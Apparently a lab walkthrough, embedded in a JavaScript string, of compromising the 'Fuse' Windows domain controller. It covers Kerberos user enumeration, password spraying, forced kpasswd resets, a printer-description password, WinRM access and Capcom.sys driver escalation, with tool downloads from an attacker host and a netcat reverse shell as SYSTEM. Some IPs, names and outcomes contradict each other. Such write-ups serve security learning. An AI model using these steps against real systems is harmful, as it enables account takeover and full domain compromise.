export const FUSE_WRITEUP = String.raw`# Fuse

Target: Windows

### About Machine:

Machine Name: Fuse

Target: 10.129.2.5

OS: Windows

### Phase 1:

Let's start with an nmap scan:

` + '```powershell' + `
┌──(kali㉿kali)-[~]
└─$ nmap -sCV -p- <-TARGET IP->
Starting Nmap 7.99 ( https://nmap.org ) at 2026-11-27 11:50 +0530
Nmap scan report for fuse.fabricorp.local (<-TARGET IP->)
Host is up (0.23s latency).
Not shown: 65514 filtered tcp ports (no-response)
PORT      STATE SERVICE      VERSION
53/tcp    open  domain       Simple DNS Plus
80/tcp    open  http         Microsoft IIS httpd 10.0
| http-methods:
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
|_http-title: Site doesn't have a title (text/html).
88/tcp    open  kerberos-sec Microsoft Windows Kerberos (server time: 2026-11-27 06:43:16Z)
135/tcp   open  msrpc        Microsoft Windows RPC
139/tcp   open  netbios-ssn  Microsoft Windows netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds Windows Server 2016 Standard 14393 microsoft-ds (workgroup: FABRICORP)
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http   Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap
3269/tcp  open  tcpwrapped
5985/tcp  open  http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf       .NET Message Framing
49666/tcp open  msrpc        Microsoft Windows RPC
49667/tcp open  msrpc        Microsoft Windows RPC
49675/tcp open  ncacn_http   Microsoft Windows RPC over HTTP 1.0
49676/tcp open  msrpc        Microsoft Windows RPC
49680/tcp open  msrpc        Microsoft Windows RPC
49691/tcp open  msrpc        Microsoft Windows RPC
49697/tcp open  msrpc        Microsoft Windows RPC
Service Info: Host: FUSE; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time:
|   date: 2026-11-27T06:44:09
|_  start_date: 2026-11-27T03:14:13
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required
| smb-security-mode:
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: required
| smb-os-discovery:
|   OS: Windows Server 2016 Standard 14393 (Windows Server 2016 Standard 6.3)
|   Computer name: Fuse
|   NetBIOS computer name: FUSE\x00
|   Domain name: fabricorp.local
|   Forest name: fabricorp.local
|   FQDN: Fuse.fabricorp.local
|_  System time: 2026-11-26T22:44:13-08:00
|_clock-skew: mean: 2h52m57s, deviation: 4h37m11s, median: 12m55s

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 702.22 seconds
` + '```' + `

#### Evidence:

- ` + '`88`' + ` → Kerberos
- ` + '`389/636`' + ` → LDAP/LDAPS
- ` + '`3268/3269`' + ` → Global Catalog
- ` + '`445`' + ` → SMB
- ` + '`5985`' + ` → WinRM
- ` + '`53`' + ` → DNS
- ` + '`fabricorp.local`' + ` → domain
- SMB signing is **required**, so don't immediately pursue SMB relay.

---

### Phase 2: Enumeration

**HTTP is a reasonable low-noise path** because it may expose application functionality, technology, usernames, or links to other services.

It was a PaperCut logger page, so PaperCut™ Print Logger is a free print logging program. Live print logs are listed below and additional CSV/Excel logs are available here. This software will only track printers locally attached to this system.

Now we have **usernames, hostnames, and potentially sensitive document names**:

- Users: ` + '`pmerton`' + `, ` + '`tlavel`' + `, ` + '`sthompson`' + `, ` + '`bhult`' + `, ` + '`administrator`' + `
- Hosts: ` + '`JUMP01`' + `, ` + '`LONWK015`' + `, ` + '`LONWK019`' + `, ` + '`LAPTOP07`' + `, ` + '`FUSE`' + `
- Interesting document: ` + '`Fabricorp01.docx`' + `
- Interesting account: ` + '`administrator`' + `

#### Path 1: ASREPRoasting

**Ask:**

What input or exposed functionality might let us move from metadata → actual file?

**Answer:**

[http://fuse.fabricorp.local/papercut/logs/csv/monthly/papercut-print-log-2020-05.csv](http://fuse.fabricorp.local/papercut/logs/csv/monthly/papercut-print-log-2020-05.csv) and [http://fuse.fabricorp.local/papercut/logs/csv/monthly/papercut-print-log-2020-06.csv](http://fuse.fabricorp.local/papercut/logs/csv/monthly/papercut-print-log-2020-06.csv)

as it is not only showing for a specific day than it is showing for whole month

> sthompson printed the most documents.

Therefore ` + '`sthompson`' + ` appearing frequently → potentially useful username

**Ask:**

Where else on this Windows domain could these usernames be useful for enumeration without guessing passwords?

Which service would you investigate next for validating/enumerating these domain accounts, and why?

**Answer:**

> **Kerberos** as we can find when an **invalid username is requested** the server will respond using the **Kerberos error** code *KRB5KDC_ERR_C_PRINCIPAL_UNKNOWN*, allowing us to determine that the username was invalid. **Valid usernames** will elicit either the **TGT in an AS-REP** response or the error *KRB5KDC_ERR_PREAUTH_REQUIRED*, indicating that the user is required to perform pre-authentication.

` + '```powershell' + `
┌──(kali㉿kali)-[~]
└─$ kerbrute userenum --dc 10.129.2.5 \
-d fabricorp.local users.txt

    __             __               __
   / /_____  _____/ /_  _______  __/ /____
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/

Version: v1.0.3 (9dad6e1) - 11/28/26 - Ronnie Flathers @ropnop

2026/11/28 00:30:02 >  Using KDC(s):
2026/11/28 00:30:02 >   10.129.2.5:88

2026/11/28 00:30:02 >  [+] VALID USERNAME:       tlavel@fabricorp.local
2026/11/28 00:30:02 >  [+] VALID USERNAME:       pmerton@fabricorp.local
2026/11/28 00:30:02 >  [+] VALID USERNAME:       bhult@fabricorp.local
2026/11/28 00:30:02 >  [+] VALID USERNAME:       administrator@fabricorp.local
2026/11/28 00:30:02 >  [+] VALID USERNAME:       bnielson@fabricorp.local
2026/11/28 00:30:02 >  [+] VALID USERNAME:       sthompson@fabricorp.local
2026/11/28 00:30:02 >  Done! Tested 6 usernames (6 valid) in 0.273 seconds
` + '```' + `

Now that we have **6 valid domain principals.**

**Ask:**

What authentication weakness could Kerberos itself reveal before we ever guess a password?

**Answer:**

[**ASREPRoast**](https://hacktricks.wiki/en/windows-hardening/active-directory-methodology/asreproast.html): If a user **doesn't have** the attribute *DONT_REQ_PREAUTH* you can **request an AS_REP message** for that user that will contain some data encrypted by a derivation of the password of the user.

` + '```powershell' + `
┌──(kali㉿kali)-[~]
└─$ impacket-GetNPUsers fabricorp.local/ -usersfile users.txt -format hashcat  -outputfile fuse-asrep.txt
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[-] User pmerton doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User tlavel doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User sthompson doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User bhult doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User administrator doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User bnielson doesn't have UF_DONT_REQUIRE_PREAUTH set
` + '```' + `

None of them had that authentication weakness. This attack path came to a dead end, so let's move a step back.

---

#### Path 2: Anonymous SMB

**Ask:**

Given the usernames you've collected, what would you investigate next to determine whether the domain exposes **useful information through SMB** without credentials?

**Answer:**

First I thought of ` + '`WinRM`' + `, but ` + '`5985`' + ` tells us a remote-management service exists, and without credentials it's usually more useful **after** we obtain valid credentials.

Also, "SMB isn't connecting" isn't enough evidence to abandon it. We need to know **how** it failed.

So we run an anonymous SMB enumeration check:

` + '```bash' + `
┌──(kali㉿kali)-[~]
└─$ smbclient -L //10.129.2.5/ -N
Anonymous login successful

        Sharename       Type      Comment
        ---------       ----      -------
Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to 10.129.2.5 failed (Error NT_STATUS_RESOURCE_NAME_NOT_FOUND)
Unable to connect with SMB1 -- no workgroup available
` + '```' + `

` + '`L`' + ` lists available shares; ` + '`N`' + ` attempts without a password.

Try explicitly connecting to a likely administrative/public share rather than listing workgroups:

` + '```bash' + `
smbclient //10.129.2.5/IPC$ -N
` + '```' + `

` + '`IPC$`' + ` is a special SMB share commonly used for inter-process communication/RPC.

**Ask:**

Does the anonymous connection to ` + '`IPC$`' + ` succeed, and if so, what commands does ` + '`smbclient`' + ` allow you to run?

**Answer:**

It succeeded, but it does not allow listing files in it with ls and dir and neither allowing mget* to download them.

**Ask:**

What happens when you connect to ` + '`print$`' + ` anonymously?

**Answer:**

` + '```powershell' + `
┌──(kali㉿kali)-[~]
└─$ smbclient //10.129.2.5/print$ -N
Anonymous login successful
tree connect failed: NT_STATUS_ACCESS_DENIED
` + '```' + `

- ` + '`IPC$`' + ` → anonymous authentication accepted.
- ` + '`print$`' + ` → anonymous authentication accepted, **share access denied**.

Therefore, anonymous SMB isn't currently giving us useful file access.

---

#### Path 3: LDAP

Let's try a **base/rootDSE query** first:

` + '```bash' + `
┌──(kali㉿kali)-[~]
└─$ ldapsearch -x -H ldap://10.129.2.5 -s base namingContexts
# extended LDIF
#
# LDAPv3
# base <> (default) with scope baseObject
# filter: (objectclass=*)
# requesting: namingContexts
#

#
dn:
namingContexts: DC=fabricorp,DC=local
namingContexts: CN=Configuration,DC=fabricorp,DC=local
namingContexts: CN=Schema,CN=Configuration,DC=fabricorp,DC=local
namingContexts: DC=DomainDnsZones,DC=fabricorp,DC=local
namingContexts: DC=ForestDnsZones,DC=fabricorp,DC=local

# search result
search: 2
result: 0 Success

# numResponses: 2
# numEntries: 1
` + '```' + `

Now that we have confirmed the domain naming context:

` + '`DC=fabricorp,DC=local`' + `

Now we can query the actual domain directory.

Try an anonymous LDAP search for users:

` + '```powershell' + `
┌──(kali㉿kali)-[~]
└─$ ldapsearch -x -H ldap://10.129.2.5 \
-b "DC=fabricorp,DC=local" \
"(objectClass=user)" sAMAccountName userPrincipalName description
# extended LDIF
#
# LDAPv3
# base <DC=fabricorp,DC=local> with scope subtree
# filter: (objectClass=user)
# requesting: sAMAccountName userPrincipalName description
#

# search result
search: 2
result: 1 Operations error
text: 000004DC: LdapErr: DSID-0C090A6C, comment: In order to perform this opera
 tion a successful bind must be completed on the connection., data 0, v3839
` + '```' + `

This came to a dead end too. We will come back to it later if needed.

---

#### Path 4: Password Reset

Have you noticed the names of the files that were printed? What if the hint is there itself?

These are the files that were printed:

- New Starter - bnielson - Notepad
- IT Budget Meeting Minutes - Notepad
- backup_tapes - Notepad
- mega_mountain_tape_request.pdf
- Fabricorp01.docx - Word
- offsite_dr_invocation - Notepad
- printing_issue_test - Notepad

At first I thought it might be ` + '`mega_mountain`' + `, but which one is closer to the target we have pursued till now?

> Fabricorp01.docx - Word

So we try:

` + '```powershell' + `
┌──(kali㉿kali)-[~]
└─$ nxc smb 10.129.2.5 -u users.txt -p 'Fabricorp01'
SMB         10.129.2.5      445    FUSE             [*] Windows Server 2016 Standard 14393 x64 (name:FUSE) (domain:fabricorp.local) (signing:True) (SMBv1:True) (Null Auth:True)
SMB         10.129.2.5      445    FUSE             [-] fabricorp.local\pmerton:Fabricorp01 STATUS_LOGON_FAILURE
SMB         10.129.2.5      445    FUSE             [-] fabricorp.local\tlavel:Fabricorp01 STATUS_PASSWORD_MUST_CHANGE
SMB         10.129.2.5      445    FUSE             [-] fabricorp.local\sthompson:Fabricorp01 STATUS_LOGON_FAILURE
SMB         10.129.2.5      445    FUSE             [-] fabricorp.local\bhult:Fabricorp01 STATUS_PASSWORD_MUST_CHANGE
SMB         10.129.2.5      445    FUSE             [-] fabricorp.local\administrator:Fabricorp01 STATUS_LOGON_FAILURE
` + '```' + `

See! Here we got a different response.

**Ask:**

Which service is specifically associated with Kerberos password changes?

What port/service should you investigate next?

**Answer:**

TCP 464 (kpasswd5)

Now we find how a domain user can change their own password through Kerberos when the DC reports ` + '`STATUS_PASSWORD_MUST_CHANGE`' + `.

**Ask:**

What tool or protocol would you use to interact with TCP 464 for a Kerberos password change?

**Answer:**

` + '`kpasswd`' + `

` + '```powershell' + `
kpasswd tlavel@FABRICORP.LOCAL
` + '```' + `

If you get:

> kpasswd: Cannot find KDC for requested realm getting initial ticket

Add this in ` + '`/etc/krb5.conf`' + `:

` + '```ini' + `
[libdefaults]
    default_realm = FABRICORP.LOCAL
    dns_lookup_realm = false
    dns_lookup_kdc = false

[realms]
    FABRICORP.LOCAL = {
        kdc = 10.129.2.5
        admin_server = 10.129.2.5
    }
` + '```' + `

We could successfully reset the password for user ` + '`tlavel`' + `:

` + '```powershell' + `
┌──(kali㉿kali)-[~]
└─$ nxc smb 10.129.109.26 -u tlavel -p 'NEW_PASSWORD' -d fabricorp.local
SMB         10.129.109.26   445    FUSE             [*] Windows Server 2016 Standard 14393 x64 (name:FUSE) (domain:fabricorp.local) (signing:True) (SMBv1:True) (Null Auth:True)
SMB         10.129.109.26   445    FUSE             [-] fabricorp.local\tlavel:NEW_PASSWORD STATUS_LOGON_FAILURE
` + '```' + `

So we move on by changing user ` + '`bhult`' + `'s password:

` + '```powershell' + `
┌──(kali㉿kali)-[~]
└─$ kpasswd bhult@FABRICORP.LOCAL
Password for bhult@FABRICORP.LOCAL:
Enter new password:
Enter it again:
Password changed.
` + '```' + `

Once we are successfully logged in:

` + '```powershell' + `
┌──(kali㉿kali)-[~]
└─$ rpcclient -U 'fabricorp.local/bhult' 10.129.109.26
Password for [FABRICORP.LOCAL\bhult]:
rpcclient $> srvinfo
        10.129.109.26  Wk Sv PDC Tim PrQ NT
        platform_id     :       500
        os version      :       10.0
        server type     :       0x80122b
rpcclient $> querydominfo
Domain:         FABRICORP
Server:
Comment:
Total Users:    66
Total Groups:   0
Total Aliases:  0
Sequence No:    1
Force Logoff:   18446744073709551615
Domain Server State:    0x1
Server Role:    ROLE_DOMAIN_PDC
Unknown 3:      0x1
rpcclient $> enumdomgroups
group:[Enterprise Read-only Domain Controllers] rid:[0x1f2]
group:[Domain Admins] rid:[0x200]
group:[Domain Users] rid:[0x201]
group:[Domain Guests] rid:[0x202]
group:[Domain Computers] rid:[0x203]
group:[Domain Controllers] rid:[0x204]
group:[Schema Admins] rid:[0x206]
group:[Enterprise Admins] rid:[0x207]
group:[Group Policy Creator Owners] rid:[0x208]
group:[Read-only Domain Controllers] rid:[0x209]
group:[Cloneable Domain Controllers] rid:[0x20a]
group:[Protected Users] rid:[0x20d]
group:[Key Admins] rid:[0x20e]
group:[Enterprise Key Admins] rid:[0x20f]
group:[DnsUpdateProxy] rid:[0x44e]
group:[IT_Accounts] rid:[0x644]
rpcclient $> netshareenumall
result was WERR_ACCESS_DENIED
rpcclient $> netshareenum
result was WERR_ACCESS_DENIED
rpcclient $> enumdomusers
user:[Administrator] rid:[0x1f4]
user:[Guest] rid:[0x1f5]
user:[krbtgt] rid:[0x1f6]
user:[DefaultAccount] rid:[0x1f7]
user:[svc-print] rid:[0x450]
user:[bnielson] rid:[0x451]
user:[sthompson] rid:[0x641]
user:[tlavel] rid:[0x642]
user:[pmerton] rid:[0x643]
user:[svc-scan] rid:[0x645]
user:[bhult] rid:[0x1bbd]
user:[dandrews] rid:[0x1bbe]
user:[mberbatov] rid:[0x1db1]
user:[astein] rid:[0x1db2]
user:[dmuir] rid:[0x1db3]
rpcclient $> queryuser 0x642
        User Name   :   tlavel
        Full Name   :
        Home Drive  :
        Dir Drive   :
        Profile Path:
        Logon Script:
        Description :
        Workstations:
        Comment     :
        Remote Dial :
        Logon Time               :      Sun, 29 Nov 2026 00:18:19 IST
        Logoff Time              :      Thu, 01 Jan 1970 05:30:00 IST
        Kickoff Time             :      Thu, 01 Jan 1970 05:30:00 IST
        Password last set Time   :      Thu, 01 Jan 1970 05:30:00 IST
        Password can change Time :      Thu, 01 Jan 1970 05:30:00 IST
        Password must change Time:      Thu, 01 Jan 1970 05:30:00 IST
        unknown_2[0..31]...
        user_rid :      0x642
        group_rid:      0x201
        acb_info :      0x00020010
        fields_present: 0x00ffffff
        logon_divs:     168
        bad_password_count:     0x00000005
        logon_count:    0x00000006
        padding1[0..7]...
        logon_hrs[0..21]...
rpcclient $> lookupnames tlavel
tlavel S-1-5-21-2633719317-1471316042-3957863514-1602 (User: 1)
` + '```' + `

**Ask:**

Since ` + '`bhult`' + ` is authenticated, what information can you enumerate about **bhult's group memberships** to determine what access it actually has?

**Answer:**

` + '```powershell' + `
rpcclient $> queryuser 0x1bbd
        User Name   :   bhult
        Full Name   :
        Home Drive  :
        Dir Drive   :
        Profile Path:
        Logon Script:
        Description :
        Workstations:
        Comment     :
        Remote Dial :
        Logon Time               :      Sun, 29 Nov 2026 00:43:18 IST
        Logoff Time              :      Thu, 01 Jan 1970 05:30:00 IST
        Kickoff Time             :      Thu, 14 Sep 30828 08:18:05 IST
        Password last set Time   :      Thu, 01 Jan 1970 05:30:00 IST
        Password can change Time :      Thu, 01 Jan 1970 05:30:00 IST
        Password must change Time:      Thu, 01 Jan 1970 05:30:00 IST
        unknown_2[0..31]...
        user_rid :      0x1bbd
        group_rid:      0x201
        acb_info :      0x00020010
        fields_present: 0x00ffffff
        logon_divs:     168
        bad_password_count:     0x00000000
        logon_count:    0x00000006
        padding1[0..7]...
        logon_hrs[0..21]...

rpcclient $> enumdomgroups
group:[Enterprise Read-only Domain Controllers] rid:[0x1f2]
group:[Domain Admins] rid:[0x200]
group:[Domain Users] rid:[0x201]
group:[Domain Guests] rid:[0x202]
group:[Domain Computers] rid:[0x203]
group:[Domain Controllers] rid:[0x204]
group:[Schema Admins] rid:[0x206]
group:[Enterprise Admins] rid:[0x207]
group:[Group Policy Creator Owners] rid:[0x208]
group:[Read-only Domain Controllers] rid:[0x209]
group:[Cloneable Domain Controllers] rid:[0x20a]
group:[Protected Users] rid:[0x20d]
group:[Key Admins] rid:[0x20e]
group:[Enterprise Key Admins] rid:[0x20f]
group:[DnsUpdateProxy] rid:[0x44e]
group:[IT_Accounts] rid:[0x644]
rpcclient $> querygroup 0x201
        Group Name:     Domain Users
        Description:    All domain users
        Group Attribute:7
        Num Members:14

rpcclient $> querygroupmem 0x201
        rid:[0x1f4] attr:[0x7]
        rid:[0x1f7] attr:[0x7]
        rid:[0x1f6] attr:[0x7]
        rid:[0x450] attr:[0x7]
        rid:[0x451] attr:[0x7]
        rid:[0x641] attr:[0x7]
        rid:[0x642] attr:[0x7]
        rid:[0x643] attr:[0x7]
        rid:[0x645] attr:[0x7]
        rid:[0x1bbd] attr:[0x7]
        rid:[0x1bbe] attr:[0x7]
        rid:[0x1db1] attr:[0x7]
        rid:[0x1db2] attr:[0x7]
        rid:[0x1db3] attr:[0x7]
` + '```' + `

We also saw a custom group:

> group:[IT_Accounts] rid:[0x644]

So we investigate it a bit more:

` + '```powershell' + `
rpcclient $> querygroup 0x644
        Group Name:     IT_Accounts
        Description:
        Group Attribute:7
        Num Members:2
rpcclient $> querygroupmem 0x644
        rid:[0x450] attr:[0x7]
        rid:[0x641] attr:[0x7]
` + '```' + `

So these members actually are:

> user:[svc-print] rid:[0x450] · user:[sthompson] rid:[0x641]

Also this machine is focused on printing, so there is a command to enumerate printers: **a Windows Win32 API function used to enumerate available printers, print servers, domains, or print providers**.

` + '```powershell' + `
rpcclient $> enumprinters
        flags:[0x800000]
        name:[\\10.129.2.5\HP-MFT01]
        description:[\\10.129.2.5\HP-MFT01,HP Universal Printing PCL 6,Central (Near IT, scan2docs password: USER_PASSWD)]
        comment:[]
` + '```' + `

**Ask:**

Which account/service does this credential belong to?

**Answer:**

Now you have two interesting service accounts:

- ` + '`svc-print`' + `
- ` + '`svc-scan`' + `

The printer description explicitly says **` + '`scan2docs password`' + `**.

Just to verify we also try the password found on the usernames found too:

` + '```powershell' + `
┌──(kali㉿kali)-[~]
└─$ crackmapexec smb 10.129.2.5 -u users -p 'USER_PASSWD' --continue-on-success
SMB         10.129.2.5      445    FUSE             [*] Windows Server 2016 Standard 14393 x64 (name:FUSE) (domain:fabricorp.local) (signing:True) (SMBv1:True)
SMB         10.129.2.5      445    FUSE             [-] fabricorp.local\Administrator:USER_PASSWD STATUS_LOGON_FAILURE
SMB         10.129.2.5      445    FUSE             [-] fabricorp.local\Guest:USER_PASSWD STATUS_LOGON_FAILURE
SMB         10.129.2.5      445    FUSE             [-] fabricorp.local\krbtgt:USER_PASSWD STATUS_LOGON_FAILURE
SMB         10.129.2.5      445    FUSE             [-] fabricorp.local\DefaultAccount:USER_PASSWD STATUS_LOGON_FAILURE
SMB         10.129.2.5      445    FUSE             [-] fabricorp.local\bnielson:USER_PASSWD STATUS_LOGON_FAILURE
SMB         10.129.2.5      445    FUSE             [-] fabricorp.local\sthompson:USER_PASSWD STATUS_LOGON_FAILURE
SMB         10.129.2.5      445    FUSE             [+] fabricorp.local\svc-print:USER_PASSWD
SMB         10.129.2.5      445    FUSE             [-] fabricorp.local\tlavel:USER_PASSWD STATUS_LOGON_FAILURE
SMB         10.129.2.5      445    FUSE             [-] fabricorp.local\pmerton:USER_PASSWD STATUS_LOGON_FAILURE
SMB         10.129.2.5      445    FUSE             [-] fabricorp.local\bhult:USER_PASSWD STATUS_LOGON_FAILURE
SMB         10.129.2.5      445    FUSE             [-] fabricorp.local\dandrews:USER_PASSWD STATUS_LOGON_FAILURE
SMB         10.129.2.5      445    FUSE             [-] fabricorp.local\mberbatov:USER_PASSWD STATUS_LOGON_FAILURE
SMB         10.129.2.5      445    FUSE             [-] fabricorp.local\astein:USER_PASSWD STATUS_LOGON_FAILURE
SMB         10.129.2.5      445    FUSE             [-] fabricorp.local\dmuir:USER_PASSWD STATUS_LOGON_FAILURE
SMB         10.129.2.5      445    FUSE             [+] fabricorp.local\svc-scan:USER_PASSWD
` + '```' + `

Let's connect to one of them, starting with ` + '`svc-scan`' + `, and it doesn't seem to connect. So let's go with ` + '`svc-print`' + `:

` + '```powershell' + `
evil-winrm -u svc-print -p 'USER_PASSWD' -i 10.129.2.5
` + '```' + `

And we were able to successfully connect to it. Once connected, navigate to the desktop where you will find your user flag.

Now we check what privileges this user has using:

` + '```powershell' + `
Evil-WinRM* PS C:\Users\svc-print\Desktop> whoami /priv

## PRIVILEGES INFORMATION

Privilege Name                Description                    State
============================= ============================== =======
SeMachineAccountPrivilege     Add workstations to domain     Enabled
SeLoadDriverPrivilege         Load and unload device drivers Enabled
SeShutdownPrivilege           Shut down the system           Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
` + '```' + `

**Why isn't this blocked by default?**

Normally, ` + '`NtLoadDriver`' + ` reads driver settings from ` + '`HKLM`' + `, which requires admin rights to modify. Tarlogic's ` + '`EoPLoadDriver`' + ` bypasses this by creating the service key under the user's own ` + '`HKCU`' + ` registry hive and passing that path to ` + '`NtLoadDriver`' + `. With ` + '`SeLoadDriverPrivilege`' + `, the driver can be loaded without writing to the admin-protected ` + '`HKLM`' + ` key.

**The vulnerable driver:**

Once we can load a driver, we use the BYOVD (Bring Your Own Vulnerable Driver) technique. ` + '`Capcom.sys`' + ` is signed but contains a vulnerable ` + '`IOCTL`' + ` that allows user-supplied code to run in kernel context by temporarily disabling SMEP. ` + '`ExploitCapcom.exe`' + `, a PoC by Tandasat, demonstrates this flaw to gain ` + '`SYSTEM`' + ` privileges by abusing the driver's kernel-level access.

` + '```powershell' + `
*Evil-WinRM* PS C:> New-Item -ItemType directory -Path C:\temp

Directory: C:\

Mode                LastWriteTime            Length    Name
------             ----------------         --------  -------

d--                 11/14/2020 8:21 AM                  temp
` + '```' + `

With a shell as ` + '`svc-print`' + `, I create a working directory and download the required tools from my attacking machine: ` + '`EoPLoadDriver.exe`' + `, ` + '`ExploitCapcom.exe`' + `, ` + '`Capcom.sys`' + `, and ` + '`nc.exe`' + `. I use ` + '`Invoke-WebRequest`' + ` to download them from a Python HTTP server, though WinRM's ` + '`upload`' + ` or ` + '`certutil`' + ` can also be used.

` + '```powershell' + `
*Evil-WinRM* PS C:\temp> Invoke-WebRequest http://10.10.15.34:8080/EOPLOADDRIVER.exe -OutFile EOPLOADDRIVER.exe
*Evil-WinRM* PS C:\temp> Invoke-WebRequest http://10.10.15.34:8080/ExploitCapcom.exe -OutFile ExploitCapcom.exe
*Evil-WinRM* PS C:\temp> Invoke-WebRequest http://10.10.15.34:8080/nc.exe -OutFile nc.exe
*Evil-WinRM* PS C:\temp> Invoke-WebRequest http://10.10.15.34:8080/Capcom.sys -OutFile Capcom.sys
*Evil-WinRM* PS C:\temp> Invoke-WebRequest http://10.10.15.34:8080/netcat.bat -OutFile netcat.bat
` + '```' + `

` + '`EoPLoadDriver`' + ` takes the service name and path to ` + '`Capcom.sys`' + `. It enables ` + '`SeLoadDriverPrivilege`' + `, creates the driver service key under the user's registry hive instead of the admin-protected ` + '`HKLM`' + ` location, and passes the key path to ` + '`NtLoadDriver`' + ` to load the driver.

` + '```powershell' + `
*Evil-WinRM* PS C:\temp> .\EOPLOADDRIVER.exe System\CurrentControlSet\FuseService C:\temp\Capcom.sys
[+] Enabling SeLoadDriverPrivilege
[+] SeLoadDriverPrivilege Enabled
[+] Loading Driver: \Registry\User\S-1-5-21-2633759417-1388056042-3937865514-2309\System\CurrentControlSet\MyService
NTSTATUS: c0000035, WinError: 0
` + '```' + `

A Netcat listener waits on port 443 for the callback. ` + '`ExploitCapcom.exe`' + ` triggers the driver's vulnerable IOCTL, allowing code execution in kernel context. The exploit uses this access to obtain the ` + '`SYSTEM`' + ` token, which is assigned to a spawned ` + '`nc.exe`' + ` process. The process then connects back as ` + '`NT AUTHORITY\\SYSTEM`' + `.

**Terminal 1:**

` + '```powershell' + `
*Evil-WinRM* PS C:\temp> .\ExploitCapcom.exe
[*] Capcom.sys exploit
[*] Capcom.sys handle was obtained as 0000000000000080
[*] Shellcode was placed at 000001D44C040009
[+] Shellcode was executed
[+] Token stealing was successful
[+] The SYSTEM shell was launched
[*] Press any key to exit this program
*Evil-WinRM* PS C:\temp>
` + '```' + `

**Terminal 2:**

` + '```powershell' + `
listening on [any] 443
connect to [10.10.15.97] from (UNKNOWN) [10.129.2.5] 59200
Microsoft Windows [Version 10.0.14393]
(c) 2016 Microsoft Corporation. All rights reserved.

C:\temp>whoami
whoami
nt authority\system

C:\temp>
` + '```' + `

The IOCTL executes the shellcode in kernel context, allowing the ` + '`SYSTEM`' + ` token to be assigned to the spawned ` + '`nc.exe`' + `. The listener receives a shell running as ` + '`NT AUTHORITY\\SYSTEM`' + `, giving us full system privileges. We can now retrieve the root flag:

Let's check the desktop first:

` + '```powershell' + `
PS C:> cd Users\Administrator\Desktop
cd Users\Administrator\Desktop

PS C:\Users\Administrator\Desktop> type root.txt
type root.txt
<-ROOT FLAG->
` + '```' + `
`;
